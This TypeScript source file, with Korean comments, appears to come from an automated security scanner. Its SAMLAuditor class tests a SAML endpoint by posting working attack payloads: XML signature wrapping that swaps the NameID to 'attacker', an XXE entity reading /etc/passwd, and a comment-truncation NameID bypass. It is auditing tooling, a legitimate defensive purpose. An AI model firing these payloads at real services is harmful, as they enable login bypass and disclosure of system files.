import type { HttpResponse } from '../shared/types/common';
import type { RequestCoordinator } from '../shared/request-coordinator';

export interface SAMLIssue {
  kind: 'XSW' | 'XXE' | 'WEAK_SIG' | 'COMMENT_TRUNCATION';
  confidence: number;
  notes: string[];
  evidence: HttpResponse | null;
}

/**
 * SAML XSW (XML Signature Wrapping) + XXE + 서명 검증 약점 탐지.
 * SAML 어서션의 구조적 변형 내성을 시험한다.
 */
export class SAMLAuditor {
  constructor(private coordinator: RequestCoordinator, private agent_id: string) {}

  async audit_acs(acs_url: string, sample_saml_response: string): Promise<SAMLIssue[]> {
    const issues: SAMLIssue[] = [];

    // XSW: Assertion 복제 (원본 다음에 공격자 어서션 추가)
    const xsw_payload = sample_saml_response.replace(
      /<saml:Assertion[^>]*>[\s\S]*?<\/saml:Assertion>/,
      (match) => `${match}${match.replace('NameID>victim</', 'NameID>attacker</')}`,
    );

    try {
      const resp = await this.coordinator.execute(this.agent_id, {
        method: 'POST',
        url: acs_url,
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `SAMLResponse=${encodeURIComponent(Buffer.from(xsw_payload).toString('base64'))}`,
      });
      if (resp.status < 400) {
        issues.push({
          kind: 'XSW',
          confidence: 0.8,
          notes: ['XSW 어서션 복제가 수락됨 - 서명 검증 결함 의심'],
          evidence: resp,
        });
      }
    } catch {
      // ignore
    }

    // XXE
    const xxe_payload = sample_saml_response.replace(
      '<?xml version="1.0"?>',
      '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
    );
    try {
      const resp = await this.coordinator.execute(this.agent_id, {
        method: 'POST',
        url: acs_url,
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `SAMLResponse=${encodeURIComponent(Buffer.from(xxe_payload).toString('base64'))}`,
      });
      if (/root:.*:0:0:/.test(resp.body)) {
        issues.push({
          kind: 'XXE',
          confidence: 0.97,
          notes: ['SAML Response에 XXE 페이로드 삽입 시 /etc/passwd 노출'],
          evidence: resp,
        });
      }
    } catch {
      // ignore
    }

    // Comment truncation (NameID 우회)
    const comment_payload = sample_saml_response.replace(
      /<saml:NameID[^>]*>([^<]+)<\/saml:NameID>/,
      '<saml:NameID>admin<!-- -->@attacker.com</saml:NameID>',
    );
    try {
      const resp = await this.coordinator.execute(this.agent_id, {
        method: 'POST',
        url: acs_url,
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: `SAMLResponse=${encodeURIComponent(Buffer.from(comment_payload).toString('base64'))}`,
      });
      if (resp.status < 400) {
        issues.push({
          kind: 'COMMENT_TRUNCATION',
          confidence: 0.75,
          notes: ['NameID 중간에 XML 주석 삽입 시 수락됨 - XML 파서 정규화 차이'],
          evidence: resp,
        });
      }
    } catch {
      // ignore
    }

    return issues;
  }
}
